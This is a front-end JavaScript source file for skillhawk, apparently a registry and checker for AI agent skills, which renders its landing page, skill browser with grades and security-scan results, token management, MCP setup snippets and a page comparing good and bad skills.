    <a class="join" href="${esc(CFG.contact.url)}" aria-label="${esc(CFG.contact.label)}"><span data-word>Join${ARROW}</span></a></div></section>`;
  }
  return `<section class="band" id="pilot" aria-labelledby="wl-h">
  <form class="wrap signup" data-tag="preorder-watch" action="${esc(CFG.signup.action)}" method="post" target="_blank">
    <div class="band-top">
      ${say}
      <div class="field">
        <label for="wl-email" class="sr">Your email</label>
        <input id="wl-email" name="email" type="email" required autocomplete="email" placeholder="you@example.com">
        <input type="hidden" name="tag" value="preorder-watch">
        <input type="hidden" name="embed" value="1">
        <p class="msg" data-note role="status" aria-live="polite"></p>
      </div>
    </div>
    <button class="join" type="submit" aria-label="Join the waitlist"><span data-word>Join${ARROW}</span></button>
  </form>
</section>`;
}

/** Reveals, count-ups, the phone red field and the receipt drift. Window listeners remove themselves once the
 *  home page is gone (another route replaced it). */
function homeMotion(root) {
  const reduce = matchMedia('(prefers-reduced-motion: reduce)').matches;
  const foot = root.querySelector('[data-copy-foot]');
  foot?.addEventListener('click', async () => {
    try { await navigator.clipboard.writeText('npx skillhawk brief'); foot.textContent = 'Copied: npx skillhawk brief'; } catch { window.scrollTo(0, 0); }
    setTimeout(() => { foot.textContent = 'Copy the command'; }, 2200);
  });
  const io = new IntersectionObserver((entries) => {
    for (const e of entries) if (e.isIntersecting) { e.target.classList.add('is-in'); io.unobserve(e.target); }
  }, { rootMargin: '0px 0px -10% 0px', threshold: 0.08 });
  root.querySelectorAll('[data-reveal],.check,.blocks,.band,.figure.hm-rise,.price-fig').forEach((el) => io.observe(el));
  const cio = new IntersectionObserver((entries) => {
    for (const e of entries) if (e.isIntersecting) {
      cio.unobserve(e.target);
      const end = +e.target.dataset.count; if (reduce) continue;
      const t0 = performance.now();
      const step = (t) => { const p = Math.min(1, (t - t0) / 900); e.target.textContent = Math.round(end * (1 - Math.pow(1 - p, 3))); if (p < 1) requestAnimationFrame(step); };
      requestAnimationFrame(step);
    }
  }, { threshold: 0.4 });
  root.querySelectorAll('[data-count]').forEach((el) => cio.observe(el));
  const field = root.querySelector('.hero-field'), rc = root.querySelector('.hero-receipt'), hero = root.querySelector('.hm-hero');
  const off = () => { removeEventListener('resize', place); removeEventListener('scroll', drift); io.disconnect(); cio.disconnect(); };
  function place() {
    if (!root.isConnected) return off();
    if (innerWidth <= 1080) field.style.top = `${rc.getBoundingClientRect().top - hero.getBoundingClientRect().top - 40}px`;
    else field.style.top = '';
  }
  let ticking = false;
  function drift() {
    if (!root.isConnected) return off();
    if (ticking) return; ticking = true;
    requestAnimationFrame(() => { const y = Math.min(scrollY, 900); rc.style.transform = `translate3d(0, ${y * -0.06}px, 0) rotate(${y * 0.0012}deg)`; ticking = false; });
  }
  place(); addEventListener('resize', place);
  if (!reduce) addEventListener('scroll', drift, { passive: true });
}

async function viewShowcase() {
  const paid = CFG.preorder?.watch;
  app.innerHTML = `
  <div class="hr-home hr-js" data-landing data-home>
<header class="nav">
  <a class="hm-mark" href="#/" aria-label="skillhawk home">skillhawk</a>
  <nav class="nav-r" aria-label="Main"><ul>
    <li><a href="#/?s=checks">Checks</a></li>
    <li class="wide"><a href="proof/">Proof</a></li>
    <li><a href="#/?s=pricing">Pricing</a></li>
    <li class="wide"><a href="#/browse">Library</a></li>
    <li><a href="https://github.com/agentwik-labs/skillhawk#readme">GitHub</a></li>
    <li><a class="hm-btn" href="https://github.com/agentwik-labs/skillhawk#readme">Install free</a></li>
  </ul></nav>
</header>

${HOME_HERO}

${launchVideo()}

<section class="sec wrap" id="cost" aria-labelledby="cost-h">
  <div class="tiles">
    <div class="tile lead-tile w2" data-reveal style="--i:0">
      <h2 id="cost-h">What the bill looks like</h2>
      <p>Nobody itemises what an unattended agent costs until the charge or the leak shows up. Two real cases.</p>
    </div>
    <div class="tile" data-reveal style="--i:2"><p class="num" data-count="13">13</p><p>secrets in 5 of the founder’s own Claude Code session logs, found on Nov 23 2026.</p></div>
    <div class="tile" data-reveal style="--i:3"><p class="num" data-count="7">7</p><p>of those 13 secrets were OpenAI keys, saved in the logs along with the chat.</p></div>
    <div class="tile" data-reveal style="--i:4"><p class="num" data-count="5">5</p><p>were passwords or tokens. One more was a private key.</p></div>
    <div class="tile" data-reveal style="--i:5"><p class="num" data-count="15">15</p><p>of his repos had agent work nobody had saved, on the same machine.</p></div>
    <div class="tile w2 dark" data-reveal style="--i:1">
      <p class="num">$1,800+</p>
      <p>billed in two days to a Max subscriber whose scheduled jobs picked up an API key. <a class="link" href="https://github.com/anthropics/claude-code/issues/37686">Read the GitHub issue (#37686)</a>.</p>
    </div>
  </div>
</section>

<section class="sec checks" id="checks" aria-labelledby="checks-h">
  <div class="wrap">
    <div class="hm-grid checks-head">
      <h2 id="checks-h" data-reveal>Eight checks, one command each.</h2>
      <p data-reveal style="--i:1">Run them one at a time, or all at once with <code>npx skillhawk brief</code>. Every line below is real output from a sample machine.</p>
    </div>
    <ul class="stack">${HOME_CHECKS.map(([name, what, c, out]) => `
      <li class="check"><div class="check-text" data-reveal><h3>${esc(name)}</h3><p>${esc(what)}</p></div>${STUB(c, out)}</li>`).join('')}
    </ul>
  </div>
</section>

${homePricing(paid)}
${homeBand(paid)}

<footer class="hm-foot">
  <div class="wrap">
    <p class="teams"><strong>Teams:</strong> $30 per developer a month ($25 yearly), five seats minimum; a $2,500 30-day pilot credited to your first year. Waitlist by email at <a class="link" href="mailto:hello@skillhawk.ai?subject=skillhawk%20Teams%20waitlist">hello@skillhawk.ai</a>.</p>
    <svg class="blocks" viewBox="0 0 896 300" role="img" aria-label="skillhawk">${BLOCKS}</svg>
    <div class="foot-links">
      <div class="col"><b>Product</b><a href="#/?s=checks">Checks</a><a href="#/?s=pricing">Pricing</a><a href="#/browse">Library</a></div>
      <div class="col"><b>Proof</b><a href="proof/">511 skills scanned</a><a href="https://github.com/anthropics/claude-code/issues/37686">The $1,800 case</a></div>
      <div class="col"><b>Code</b><a href="https://github.com/agentwik-labs/skillhawk#readme">GitHub (MIT)</a><a href="https://github.com/agentwik-labs/skillhawk#readme">MCP server and plugin</a></div>
      <div class="contact"><b>Contact</b><a href="mailto:hello@skillhawk.ai">hello@skillhawk.ai</a><span>Runs locally. No account, no key.</span></div>
    </div>
    <div class="foot-end">
      <span>© 2026 skillhawk · MIT licence · ${location.hostname === 'skillhawk.ai' ? 'No cookies. Anonymous visit counts (Cloudflare Web Analytics).' : 'No cookies, no analytics.'}</span>
      <button class="hm-btn" type="button" data-copy-foot>Copy the command</button>
    </div>
  </div>
</footer>
  </div>`;
  bindSignups(app);
  copyButtons(app);
  homeMotion(app.querySelector('.hr-home'));
}

function viewTeams() {
  app.innerHTML = `
  <div class="lp" data-landing>
    ${lpNav()}
    <section class="lp-hero v-hero">
      <h1 class="lp-sentence v-h1">One policy for every agent. Knowledge that outlasts people.</h1>
      <p class="lp-lede">Skillhawk Teams keeps one set of rules across Claude Code, Codex, Gemini CLI and GitHub Copilot on every developer's machine and shows it held, and keeps a team's context when someone leaves &mdash; from git history and opt-in sharing, never from agent sessions. The company vault, offboarding, team knowledge and exit interviews are built and run today for pilot teams; self-serve checkout ($30 per developer a month) is a waitlist while we wire payment.</p>
      ${launchVideoTeams()}
    </section>
    ${protectSection('vault')}
    ${pricingSection('pricing-teams')}
    ${teamsCta('su-teams')}
    ${lpFooter()}
  </div>`;
  bindSignups(app);
  copyButtons(app);
}

async function viewBrowse(params) {
  const q = params.get('q') || '';
  const category = params.get('category') || '';
  const scope = params.get('scope') || '';
  const [stats, { skills }, { orgs }, lib] = await Promise.all([
    api('/api/stats'),
    api(`/api/skills?${new URLSearchParams({ q, category, scope, limit: 300 })}`),
    api('/api/orgs'),
    loadLibrary(),
  ]);
  const grade = lib ? params.get('grade') || '' : '';
  const secure = lib ? params.get('secure') || '' : '';
  if (grade || secure) skills.splice(0, skills.length, ...skills.filter((x) => { const j = lib.byId.get(x.id); return j && (!grade || j.grade === grade) && (!secure || j.secure === secure); }));
  const cardL = (x) => card(x, lib);
  const cats = Object.keys(stats.categories).sort((a, b) => stats.categories[b] - stats.categories[a]);
  const source = params.get('source');
  if (source) skills.splice(0, skills.length, ...skills.filter((x) => (x.source ? x.source.repo.replace('https://github.com/', '') : 'agentwik-labs/skillhawk') === source));
  const setParam = (k, v) => { const p = new URLSearchParams(params); v ? p.set(k, v) : p.delete(k); location.hash = `#/browse?${p}`; };
  const mine = !me.anonymous && me.org ? skills.filter((s) => s.scope === me.org) : [];
  const showMine = mine.length && !q && !category && !scope && !params.get('grade') && !params.get('secure');

  app.innerHTML = h`
    <section class="hero">
      <div>
        <h1>Free grades for every public agent skill we track.</h1>
        <p>Each skill is graded A to F by <code>skillhawk review</code> and checked by <code>skillhawk secure</code>, re-run every week. Grade your own skills the same way, free: <code>npx skillhawk review skills/</code></p>
      </div>
      <div class="stats" aria-label="Registry stats">
        <div><b>${stats.skills}</b><span>Skills</span></div>
        <div><b>${stats.public}</b><span>Open source</span></div>
        <div><b>${me.anonymous ? orgs.length : stats.private}</b><span>${me.anonymous ? 'Publishers' : 'Private to you'}</span></div>
      </div>
    </section>
    <form class="searchbar" id="search" role="search">
      <input name="q" type="search" value="${q}" placeholder="Search skills: code review, deploy, PCI, postmortem…" aria-label="Search skills">
      <select name="scope" aria-label="Publisher" style="max-width:220px">
        <option value="">All publishers</option>
        ${raw(orgs.map((o) => `<option value="${esc(o.slug)}" ${o.slug === scope ? 'selected' : ''}>@${esc(o.slug)} (${o.skillCount})</option>`).join(''))}
      </select>
      ${raw(lib ? `<select name="grade" aria-label="Grade" style="max-width:150px"><option value="">Any grade</option>${['A', 'B', 'C', 'D', 'F'].map((g) => `<option value="${g}" ${g === grade ? 'selected' : ''}>Grade ${g} (${lib.grades[g]})</option>`).join('')}</select>
      <select name="secure" aria-label="Security" style="max-width:190px"><option value="">Any security result</option>${['clean', 'low', 'medium', 'high'].map((k) => `<option value="${k}" ${k === secure ? 'selected' : ''}>${k === 'clean' ? 'Clean' : `${k[0].toUpperCase()}${k.slice(1)} risk`} (${lib.secure[k]})</option>`).join('')}</select>` : '')}
      <button class="primary" type="submit">Search</button>
    </form>
    ${raw(lib ? `<p class="muted judge-note">Grades and security results come from <code>skillhawk review</code> and <code>skillhawk secure</code>, run over every public skill. Private company skills are not graded here.</p>` : '')}
    <div class="chips" role="group" aria-label="Categories">
      <button type="button" class="chip ${category ? '' : 'on'}" data-cat="">All</button>
      ${raw(cats.map((c) => `<button type="button" class="chip ${c === category ? 'on' : ''}" data-cat="${esc(c)}">${esc(CATEGORY_LABELS[c] || c)} · ${stats.categories[c]}</button>`).join(''))}
    </div>
    ${raw(showMine ? h`<div class="section-title"><h2>Your organization · @${me.org}</h2><a href="#/orgs/${me.org}" class="muted">Manage</a></div><div class="grid">${raw(mine.map(cardL).join(''))}</div>` : '')}
    <div class="section-title"><h2>${source ? `From ${source} · ${skills.length}` : q || category || scope ? `${skills.length} result${skills.length === 1 ? '' : 's'}` : 'All skills'}</h2>
      ${raw(me.anonymous ? '<span class="muted">Running a private registry (Teams)? <button type="button" class="linkbtn" onclick="document.getElementById(\'auth\').click()">Sign in with an org token</button></span>' : '')}</div>
    ${raw(skills.length ? `<div class="grid">${skills.filter((s) => !showMine || s.scope !== me.org).map(cardL).join('')}</div>` : '<div class="empty">No skills match. Try fewer words.</div>')}
  `;
  document.getElementById('search').addEventListener('submit', (e) => {
    e.preventDefault();
    const fd = new FormData(e.target);
    const p = new URLSearchParams(params);
    for (const k of ['q', 'scope', 'grade', 'secure']) fd.get(k) ? p.set(k, fd.get(k)) : p.delete(k);
    location.hash = `#/browse?${p}`;
  });
  app.querySelectorAll('[data-cat]').forEach((b) => b.addEventListener('click', () => setParam('category', b.dataset.cat)));
}

const INSTALL_TABS = [
  ['claude', 'Claude Code'], ['codex', 'Codex'], ['cursor', 'Cursor'], ['agents', 'AGENTS.md'], ['all', 'All agents'],
];

function judgePanel(j) {
  const n = j.findings.high + j.findings.medium + j.findings.low;
  const sn = j.secureFindings.high + j.secureFindings.medium + j.secureFindings.low;
  const li = (f) => `<li title="${esc(f.rule)}"><span class="sev ${f.severity}">${f.severity}</span> ${esc(f.file)}:${f.line} <span class="muted">${esc(f.message)}</span></li>`;
  return `<div class="panel judge-panel">
    <h3>Skillhawk's judgement</h3>
    <p class="jp-grade">${judgeChips(j)}<span>${j.score}/100 · ~${j.tokens} tokens</span></p>
    <img class="jp-badge" src="media/badges/${esc(j.id.split('/')[0].slice(1))}/${esc(j.name)}.svg" alt="Skillhawk badge: grade ${esc(j.grade)}, ${j.secure === 'clean' || j.secure === 'low' ? 'secure' : 'security findings'}" onerror="this.remove()">
    <p class="jp-line"><b>Review:</b> ${n ? `${n} finding${n === 1 ? '' : 's'} (${j.findings.high} high, ${j.findings.medium} medium, ${j.findings.low} low)` : 'no findings'}</p>
    ${j.top.length ? `<ul class="files">${j.top.map(li).join('')}</ul>` : ''}
    <p class="jp-line"><b>Security:</b> ${esc(SECURE_LABEL[j.secure])}${sn ? ` (${j.secureFindings.high} high, ${j.secureFindings.medium} medium, ${j.secureFindings.low} low)` : ''}</p>
    ${j.secureTop.length ? `<ul class="files">${j.secureTop.map(li).join('')}</ul>` : ''}
    <p class="muted" style="font-size:13px;margin:8px 0 0">Run it yourself: <code>skillhawk review</code> and <code>skillhawk secure</code> on the skill folder.</p>
  </div>`;
}

async function viewSkill(id, filePath) {
  const [s, lib] = await Promise.all([api(`/api/skills/${id}`), loadLibrary()]);
  const j = lib?.byId.get(s.id);
  const base = `#/skill/${s.id}/file/`;
  let main;
  if (filePath) {
    const text = await api(`/api/skills/${s.id}/files/${filePath.split('/').map(encodeURIComponent).join('/')}`, { raw: true });
    main = filePath.endsWith('.md')
      ? `<article class="md">${markdown(text, base + filePath.replace(/[^/]+$/, ''))}</article>`
      : `<article class="md"><pre><code>${esc(text)}</code></pre></article>`;
  } else {
    const { fm, body } = splitFrontmatter(s.skillMd);
    main = `<article class="md">${fm ? `<div class="frontmatter">${esc(fm)}</div>` : ''}${markdown(body, base)}</article>`;
  }
  const ref = installRef(s);
  app.innerHTML = h`
    <div class="crumbs"><a href="#/browse">Skills</a> / <a href="#/orgs/${s.scope}">@${s.scope}</a> / ${s.name}${raw(filePath ? ` / <span class="mono">${esc(filePath)}</span>` : '')}</div>
    <div class="detail">
      <div>
        <div class="meta" style="margin-bottom:8px"><span class="badge ${s.visibility}">${s.visibility}</span><span class="tag">${CATEGORY_LABELS[s.category] || s.category}</span>${raw(s.tags.map((t) => `<span class="tag">${esc(t)}</span>`).join(''))}</div>
        <h1>${s.title}</h1>
        <p class="lede">${s.summary}</p>
        ${raw(main)}
      </div>
      <aside>
        ${raw(j ? judgePanel(j) : '')}
        <div class="panel">
          <h3>Install</h3>
          <div class="tabs" role="tablist">${raw(INSTALL_TABS.map(([k, l], i) => `<button type="button" role="tab" data-tab="${k}" class="${i === 0 ? 'on' : ''}">${l}</button>`).join(''))}</div>
          <div id="install-cmd">${raw(cmd(`npx skillhawk install ${ref} --agent claude`))}</div>
          <p class="muted" style="font-size:13px;margin:10px 0 0">Add <code>-g</code> to install for every project, <code>--save</code> to record it in <code>skills.json</code>.${raw(s.visibility === 'private' ? ' Private: run <code>skillhawk login --token …</code> first.' : '')}</p>
        </div>
        <div class="panel">
          <h3>Use over MCP</h3>
          <p class="muted" style="font-size:13px;margin:0 0 8px">Connected agents call <code>get_skill</code> with:</p>
          ${raw(cmd(s.id))}
          <p style="font-size:13px;margin:10px 0 0"><a href="#/connect">Connect an agent →</a></p>
        </div>
        ${raw(j ? '' : `<div class="panel">
          <h3>Security scan</h3>
          ${!s.scan ? '<p class="muted" style="margin:0;font-size:13px">Not scanned.</p>'
            : !s.scan.findings.length ? '<p style="margin:0;font-size:14px"><span class="badge public">Passed</span> No risky patterns in instructions or scripts.</p>'
            : `<p style="margin:0 0 8px;font-size:14px"><span class="badge private">${s.scan.warning} to review</span> No blocking issues.</p><ul class="files">${s.scan.findings.map((f) => `<li title="${esc(f.rule)}">${esc(f.file)}:${f.line} <span class="muted">${esc(f.message)}</span></li>`).join('')}</ul>`}
        </div>`)}
        <div class="panel">
          <h3>Files</h3>
          <ul class="files">${raw(s.files.map((f) => `<li><a href="${f === 'SKILL.md' ? `#/skill/${esc(s.id)}` : base + esc(f)}">${esc(f)}</a></li>`).join(''))}</ul>
        </div>
        <div class="panel">
          <h3>Details</h3>
          <dl class="kv">
            <dt>Version</dt><dd>${s.version}${raw(s.versions.length > 1 ? ` <span class="muted">(${s.versions.length} versions)</span>` : '')}</dd>
            <dt>Publisher</dt><dd><a href="#/orgs/${s.scope}">@${s.scope}</a></dd>
            <dt>Author</dt><dd>${s.author || '—'}</dd>
            ${raw(s.source ? h`<dt>Source</dt><dd><a href="${s.source.repo}/tree/${s.source.commit}/${s.source.path}" target="_blank" rel="noopener noreferrer">${s.source.repo.replace('https://github.com/', '')}</a> <span class="muted mono" style="font-size:11.5px">${s.source.commit.slice(0, 7)}</span></dd>` : '')}
            <dt>License</dt><dd>${s.license || '—'}</dd>
            <dt>Updated</dt><dd>${fmtDate(s.publishedAt)}</dd>
            <dt>Checksum</dt><dd class="mono" style="word-break:break-all;font-size:11.5px">${s.checksum.slice(0, 23)}…</dd>
          </dl>
        </div>
      </aside>
    </div>`;
  app.querySelectorAll('[data-tab]').forEach((b) => b.addEventListener('click', () => {
    app.querySelectorAll('[data-tab]').forEach((x) => x.classList.toggle('on', x === b));
    document.getElementById('install-cmd').innerHTML = cmd(`npx skillhawk install ${ref} --agent ${b.dataset.tab}`);
    copyButtons(document.getElementById('install-cmd'));
  }));
  copyButtons(app);
}

async function viewOrgs() {
  const { orgs } = await api('/api/orgs');
  app.innerHTML = h`
    <div class="page-head"><h1>Organizations</h1><p>Every skill belongs to a publisher. Community skills live under <code>@skillyard</code>; companies publish under their own scope and choose, per skill, whether it is public or private to their tokens.</p></div>
    <table class="list"><thead><tr><th>Publisher</th><th>About</th><th>Skills</th></tr></thead><tbody>
      ${raw(orgs.map((o) => h`<tr><td><a href="#/orgs/${o.slug}"><strong>@${o.slug}</strong></a><div class="muted" style="font-size:13px">${o.name}</div></td><td>${o.description}</td><td>${o.skillCount}${raw(o.privateCount ? ` <span class="badge private">${o.privateCount} private</span>` : '')}</td></tr>`).join(''))}
    </tbody></table>`;
}

async function viewOrg(slug) {
  const org = await api(`/api/orgs/${slug}`);
  const canManage = !STATIC && (me.admin || (me.org === slug && me.scopes?.includes('publish')));
  app.innerHTML = h`
    <div class="crumbs"><a href="#/orgs">Organizations</a> / @${org.slug}</div>
    <div class="page-head"><h1>${org.name}</h1><p>${org.description}${raw(org.website ? ` · <a href="${esc(org.website)}" rel="noopener noreferrer" target="_blank">${esc(org.website.replace(/^https?:\/\//, ''))}</a>` : '')}</p></div>
    ${raw(!org.member && slug !== 'skillyard' ? '<div class="notice">You are seeing this organization\'s public skills. Members sign in with an org token to see private ones.</div>' : '')}
    <div class="section-title"><h2>Skills · ${org.skills.length}</h2></div>
    ${raw(org.skills.length ? `<div class="grid">${org.skills.map(card).join('')}</div>` : '<div class="empty">No skills visible yet.</div>')}
    ${raw(canManage ? '<div id="manage"></div>' : '')}`;
  if (canManage) renderManage(slug);
}

async function renderManage(slug) {
  const el = document.getElementById('manage');
  const [{ tokens }, { events }] = await Promise.all([api(`/api/orgs/${slug}/tokens`), api(`/api/orgs/${slug}/events`)]);
  el.innerHTML = h`
    <div class="section-title"><h2>Access tokens</h2></div>
    <p class="muted" style="margin-top:-6px">Give each teammate or CI job its own read token; give publish tokens only to maintainers. Tokens are shown once.</p>
    <form id="new-token" class="row" style="margin-bottom:12px">
      <input name="name" placeholder="Name, e.g. laptop-dana or ci" required style="max-width:280px">
      <select name="scopes" style="max-width:200px"><option value="read">read</option><option value="read,publish">read + publish</option></select>
      <button class="primary">Create token</button>
    </form>
    <div id="token-out"></div>
    <table class="list"><thead><tr><th>Name</th><th>Scopes</th><th>Created</th><th>Last used</th><th></th></tr></thead><tbody>
      ${raw(tokens.map((t) => h`<tr><td>${t.name} <span class="muted mono">${t.id}</span></td><td>${t.scopes.join(', ')}</td><td>${fmtDate(t.createdAt)}</td><td>${t.lastUsedAt ? fmtDate(t.lastUsedAt) : 'never'}</td><td><button type="button" class="ghost" data-revoke="${t.id}">Revoke</button></td></tr>`).join(''))}
    </tbody></table>
    <div class="section-title"><h2>Activity</h2></div>
    ${raw(events.length ? `<table class="list"><tbody>${events.slice(0, 30).map((e) => h`<tr><td class="muted">${new Date(e.at).toLocaleString()}</td><td>${e.type}</td><td class="mono">${e.skill ? `${e.skill}${e.version ? `@${e.version}` : ''}` : e.tokenId || ''}</td></tr>`).join('')}</tbody></table>` : '<div class="empty">No activity yet.</div>')}`;
  document.getElementById('new-token').addEventListener('submit', async (e) => {
    e.preventDefault();
    const fd = new FormData(e.target);
    try {
      const t = await api(`/api/orgs/${slug}/tokens`, { method: 'POST', body: { name: fd.get('name'), scopes: fd.get('scopes').split(',') } });
      await renderManage(slug);
      document.getElementById('token-out').innerHTML = `<div class="notice">New token for <strong>${esc(t.name)}</strong> — copy it now, it won't be shown again:${cmd(t.token)}</div>`;
      copyButtons(document.getElementById('token-out'));
    } catch (err) { alertInline(el, err.message); }
  });
  el.querySelectorAll('[data-revoke]').forEach((b) => b.addEventListener('click', async () => {
    b.disabled = true;
    try { await api(`/api/orgs/${slug}/tokens/${b.dataset.revoke}`, { method: 'DELETE' }); await renderManage(slug); } catch (err) { alertInline(el, err.message); }
  }));
}

function alertInline(el, msg) {
  const p = document.createElement('p');
  p.className = 'error';
  p.setAttribute('role', 'alert');
  p.textContent = msg;
  el.prepend(p);
}

function viewConnect() {
  const url = `${ORIGIN}/mcp`;
  const tok = '${SKILLYARD_TOKEN}';
  const agents = [
    ['Claude Code', 'Adds Skillhawk as a remote MCP server for every project.', `claude mcp add --transport http --scope user skillhawk ${url} --header "Authorization: Bearer $SKILLYARD_TOKEN"`],
    ['OpenAI Codex', 'Append to ~/.codex/config.toml.', `[mcp_servers.skillyard]\nurl = "${url}"\nbearer_token_env_var = "SKILLYARD_TOKEN"`],
    ['Cursor', 'Add to .cursor/mcp.json in your project.', JSON.stringify({ mcpServers: { skillyard: { url, headers: { Authorization: 'Bearer ${env:SKILLYARD_TOKEN}' } } } }, null, 2)],
    ['VS Code / Copilot', 'Add to .vscode/mcp.json.', JSON.stringify({ servers: { skillyard: { type: 'http', url, headers: { Authorization: 'Bearer ${env:SKILLYARD_TOKEN}' } } } }, null, 2)],
    ['Gemini CLI', 'Add to ~/.gemini/settings.json.', JSON.stringify({ mcpServers: { skillyard: { httpUrl: url, headers: { Authorization: 'Bearer $SKILLYARD_TOKEN' } } } }, null, 2)],
    ['Claude Desktop & stdio clients', 'Runs a local stdio bridge to this registry.', JSON.stringify({ mcpServers: { skillyard: { command: 'npx', args: ['-y', 'skillyard', 'mcp'], env: { SKILLYARD_REGISTRY: ORIGIN, SKILLYARD_TOKEN: '<your token>' } } } }, null, 2)],
  ];
  void tok;
  app.innerHTML = h`
    <div class="page-head"><h1>Connect an agent</h1><p>Two ways to give an agent your skills. <strong>Install</strong> copies skills into the folder the agent already reads, so they work offline and load automatically. <strong>MCP</strong> lets the agent search the whole registry live and pull a skill when a task calls for it — useful when your company has more skills than you want installed.</p></div>
    <div class="steps">
      <div class="step"><h3>1 · Point the CLI at this registry</h3><p>Private skills need an org token; public ones don't.</p>${raw(cmd(`npx skillhawk login --registry ${ORIGIN} --token sy_…`))}</div>
      <div class="step"><h3>2 · Install skills into your agents</h3><p>Detects Claude Code, Codex, Cursor and AGENTS.md in the current project; pick explicitly with <code>--agent</code>.</p>${raw(cmd('npx skillhawk install code-review @acme/deploy-runbook --agent claude,codex --save'))}<p style="margin-top:12px">Teammates then run one command to get the same set:</p>${raw(cmd('npx skillhawk sync'))}</div>
      <div class="step"><h3>3 · Or connect over MCP</h3><p>When you run <code>skillhawk serve</code>, your registry also serves MCP at <code>${url}</code> with tools <code>search_skills</code>, <code>get_skill</code> and <code>read_skill_file</code>, and every skill as a prompt. <code>npx skillhawk connect &lt;agent&gt; --write</code> sets this up for you.</p></div>
    </div>
    <div class="section-title"><h2>MCP config by agent</h2><span class="muted">export SKILLYARD_TOKEN=sy_… first</span></div>
    <div class="agents-grid">${raw(agents.map(([name, note, snippet]) => h`<div class="panel"><h3>${name}</h3><p class="muted" style="font-size:13px;margin:0 0 8px">${note}</p>${raw(cmd(snippet))}</div>`).join(''))}</div>`;
  copyButtons(app);
}

const CAUGHT = { scan: 'Security scan', validate: 'Format check', eval: 'Lift eval', review: 'Human review' };

function registryLink(p) {
  const m = /registry\/public\/([a-z0-9-]+)$/.exec(p) || /seed\/orgs\/([a-z0-9-]+)\/skills\/([a-z0-9-]+)$/.exec(p);
  if (!m) return null;
  return m[2] ? `#/skill/@${m[1]}/${m[2]}` : `#/skill/@skillyard/${m[1]}`;
}

function codeBlock(side) {
  return `<div class="code-lines">${side.lines.map((l) => `<div class="${l.hit ? 'hit' : ''}"><span class="ln">${l.n}</span><span>${esc(l.text) || ' '}</span></div>`).join('')}${side.truncated ? '<div class="more">…</div>' : ''}</div>`;
}

function verdict(l) {
  const b = l.bad;
  const crit = b.scan.filter((f) => f.severity === 'critical');
  if (crit.length) return ['bad', `Blocked: ${crit[0].message}`];
  if (b.errors.length) return ['bad', `Rejected: ${b.errors[0]}`];
  const warn = [...b.warnings, ...b.scan.map((f) => f.message)];
  if (warn.length) return ['warn', `Warning: ${warn[0]}`];
  if (l.caughtBy.includes('eval')) return ['quiet', 'Passes every static check. Only measuring catches it.'];
  return ['quiet', 'Passes every check. Only a human reviewer catches it.'];
}

async function viewExamples(params) {
  const data = await (await fetch('examples.json')).json();
  const kind = params.get('kind') || '';
  const lessons = data.lessons.filter((l) => !kind || l.kind === kind);
  const pct = (x) => `${Math.round(x * 100)}%`;
  app.innerHTML = h`
    <div class="page-head"><h1>Good skills, bad skills</h1>
    <p>Twelve skills that look reasonable and aren't, each next to a version that works. Every verdict below is the real output of <code>skillhawk validate</code>, <code>skillhawk scan</code> or <code>skillhawk eval</code>, not a description of what they'd say. The bad ones live in <a href="https://github.com/agentwik-labs/skillhawk/tree/main/examples/bad">examples/bad</a> so you can test your own tools on them; don't install them.</p></div>
    <div class="chips" role="group" aria-label="Filter">
      ${raw(['', 'security', 'quality'].map((k) => `<button type="button" class="chip ${k === kind ? 'on' : ''}" data-kind="${k}">${k ? k[0].toUpperCase() + k.slice(1) : 'All'} · ${data.lessons.filter((l) => !k || l.kind === k).length}</button>`).join(''))}
    </div>
    ${raw(lessons.map((l, i) => {
      const [vk, vtext] = verdict(l);
      const link = registryLink(l.good.path);
      const m = l.measured;
      return h`<section class="lesson" id="${l.id}">
        <div class="lesson-head">
          <span class="lesson-n">${String(i + 1).padStart(2, '0')}</span>
          <h2>${l.title}</h2>
          <span class="badge ${l.kind === 'security' ? 'private' : 'public'}">${l.kind}</span>
          <span class="muted caught">Caught by: ${l.caughtBy.map((c) => CAUGHT[c]).join(', ')}</span>
        </div>
        <p class="why">${l.why}</p>
        <div class="pair">
          <div class="side bad-side">
            <div class="side-head"><strong>Bad</strong> <span class="mono">${l.bad.name}/${l.bad.file}</span></div>
            <div class="verdict ${vk}">${vtext}</div>
            ${raw(codeBlock(l.bad))}
            ${raw(l.bad.scan.length + l.bad.warnings.length + l.bad.errors.length > 1 ? `<ul class="findings">${[...l.bad.errors.map((e) => ['error', e]), ...l.bad.scan.map((f) => [f.severity, `${f.file}:${f.line} ${f.message}`]), ...l.bad.warnings.map((w) => ['warning', w])].map(([sev, t]) => `<li><span class="sev ${sev}">${sev}</span> ${esc(t)}</li>`).join('')}</ul>` : '')}
          </div>
          <div class="side good-side">
            <div class="side-head"><strong>Good</strong> <span class="mono">${l.good.name}/${l.good.file}</span>${raw(link ? ` <a href="${link}">open in registry →</a>` : '')}</div>
            <div class="verdict ok">${l.good.blocked ? 'Check failed' : `Passes: ${l.good.scan.length ? `${l.good.scan.length} warning(s) to review` : 'format check and security scan clean'}`}</div>
            ${raw(codeBlock(l.good))}
          </div>
        </div>
        ${raw(m ? h`<div class="measured"><strong>Measured</strong> (${m.model}, ${m.runs} runs per condition): no skill ${pct(m.without)} · this bad skill ${pct(m.withBad)}${raw(m.withGood != null ? ` · the good skill ${esc(pct(m.withGood))}` : '')}${raw(m.note ? ` <span class="muted">${esc(m.note)}</span>` : '')}</div>` : '')}
        <p class="fix"><strong>Fix:</strong> ${l.fix}</p>
      </section>`;
    }).join(''))}`;
  app.querySelectorAll('[data-kind]').forEach((b) => b.addEventListener('click', () => { location.hash = b.dataset.kind ? `#/examples?kind=${b.dataset.kind}` : '#/examples'; }));
}

// ---- skill builder (no server needed) -------------------------------------------------

let GEN = null;
const builder = { gen: null, answers: {} };

const CRC = (() => { const t = new Uint32Array(256); for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; t[n] = c >>> 0; } return t; })();
const crc32 = (b) => { let c = 0xffffffff; for (const x of b) c = CRC[(c ^ x) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
/** A stored (uncompressed) zip: enough for a folder of small text files. */
function zip(files) {
  const enc = new TextEncoder();
  const parts = [];
  const central = [];
  let offset = 0;
  for (const [name, text] of Object.entries(files)) {
    const nb = enc.encode(name);
    const data = enc.encode(text);
    const crc = crc32(data);
    const local = new DataView(new ArrayBuffer(30));
